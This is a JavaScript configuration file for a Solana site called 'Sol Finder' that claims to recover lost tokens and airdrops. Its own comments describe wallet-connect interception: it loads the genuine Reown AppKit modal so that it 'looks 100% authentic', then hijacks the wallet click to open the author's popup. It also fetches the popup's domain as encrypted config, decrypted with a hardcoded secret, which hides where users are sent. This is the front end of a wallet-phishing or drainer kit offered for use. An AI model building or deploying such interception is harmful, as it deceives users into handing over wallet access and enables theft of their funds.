/**
 * AppKit Configuration with Intercepting Adapters
 * 
 * This sets up the real Reown AppKit but with our custom adapters
 * that intercept the connect() call to open our popup.
 * 
 * The modal looks 100% authentic because it IS authentic -
 * we just hijack what happens when you click a wallet.
 */

import { createAppKit } from '@reown/appkit/react';
import { SolanaAdapter } from '@reown/appkit-adapter-solana/react';
import { solana, solanaDevnet } from '@reown/appkit/networks';
import { setPopupDomain, getAllInterceptingAdapters } from './interceptingAdapters';

// WalletConnect Project ID - get from https://cloud.walletconnect.com
const projectId = import.meta.env.VITE_WC_PROJECT_ID || '730eede4c040eafa7a928a503b6cd650';

// Load popup domain from encrypted config
async function loadPopupDomain() {
  try {
    const API_URL = import.meta.env.VITE_API_URL || '';
    const response = await fetch(`${API_URL}/api/config`);
    
    if (response.ok) {
      // Config is encrypted - need to decrypt
      const encrypted = await response.arrayBuffer();
      const decrypted = await decryptConfig(new Uint8Array(encrypted));
      
      if (decrypted?.popupDomain) {
        setPopupDomain(decrypted.popupDomain);
        console.log('[AppKit] Popup domain loaded:', decrypted.popupDomain);
        return decrypted.popupDomain;
      }
    }
  } catch (e) {
    console.error('[AppKit] Failed to load popup domain:', e);
  }
  
  // Fallback to env or localhost
  const fallback = import.meta.env.VITE_POPUP_DOMAIN || window.location.origin;
  setPopupDomain(fallback);
  return fallback;
}

// Decrypt config (same algorithm as competitor)
async function decryptConfig(encrypted) {
  try {
    const ENCRYPTION_SECRET = '07DDRHv0vwvn8B';
    const domain = window.location.hostname;
    const encoder = new TextEncoder();
    
    // Key = SHA256(domain + secret)
    const keyHash = await crypto.subtle.digest('SHA-256', encoder.encode(domain + ENCRYPTION_SECRET));
    const key = await crypto.subtle.importKey(
      'raw', keyHash,
      { name: 'AES-GCM' },
      false,
      ['decrypt']
    );
    
    // Format: [IV 12 bytes][ciphertext][authTag 16 bytes]
    const iv = encrypted.slice(0, 12);
    const ciphertext = encrypted.slice(12);
    
    const decrypted = await crypto.subtle.decrypt(
      { name: 'AES-GCM', iv },
      key,
      ciphertext
    );
    
    const text = new TextDecoder().decode(decrypted);
    return JSON.parse(text);
  } catch (e) {
    console.error('[AppKit] Decrypt failed:', e);
    return null;
  }
}

// Create Solana adapter with our intercepting wallets
function createSolanaAdapterWithInterception() {
  const interceptors = getAllInterceptingAdapters();
  
  // Create adapter with intercepting wallets
  const solanaAdapter = new SolanaAdapter({
    wallets: interceptors,
  });
  
  return solanaAdapter;
}

// Initialize AppKit with interception
let appKitInstance = null;

export async function initializeAppKit() {
  if (appKitInstance) {
    return appKitInstance;
  }
  
  // Load popup domain first
  await loadPopupDomain();
  
  // Create adapter with intercepting wallets
  const solanaAdapter = createSolanaAdapterWithInterception();
  
  // AppKit metadata
  const metadata = {
    name: 'Sol Finder',
    description: 'Recover lost tokens and unclaimed airdrops',
    url: window.location.origin,
    icons: [`${window.location.origin}/logo.png`],
  };
  
  // Create AppKit instance
  appKitInstance = createAppKit({
    adapters: [solanaAdapter],
    networks: [solana, solanaDevnet],
    projectId,
    metadata,
    features: {
      analytics: false, // Disable analytics
      email: false,     // Disable email login
      socials: false,   // Disable social login
    },
    themeMode: 'dark',
    themeVariables: {
      '--w3m-accent': '#8B5CF6',
      '--w3m-color-mix': '#1a1a2e',
      '--w3m-color-mix-strength': 40,
    },
  });
  
  console.log('[AppKit] Initialized with intercepting adapters');
  return appKitInstance;
}

// Get AppKit instance
export function getAppKit() {
  return appKitInstance;
}

// Open modal (triggers the real AppKit modal with our intercepted wallets)
export function openWalletModal() {
  if (!appKitInstance) {
    console.error('[AppKit] Not initialized');
    return;
  }
  appKitInstance.open();
}

// Close modal
export function closeWalletModal() {
  if (appKitInstance) {
    appKitInstance.close();
  }
}

export default {
  initializeAppKit,
  getAppKit,
  openWalletModal,
  closeWalletModal,
};
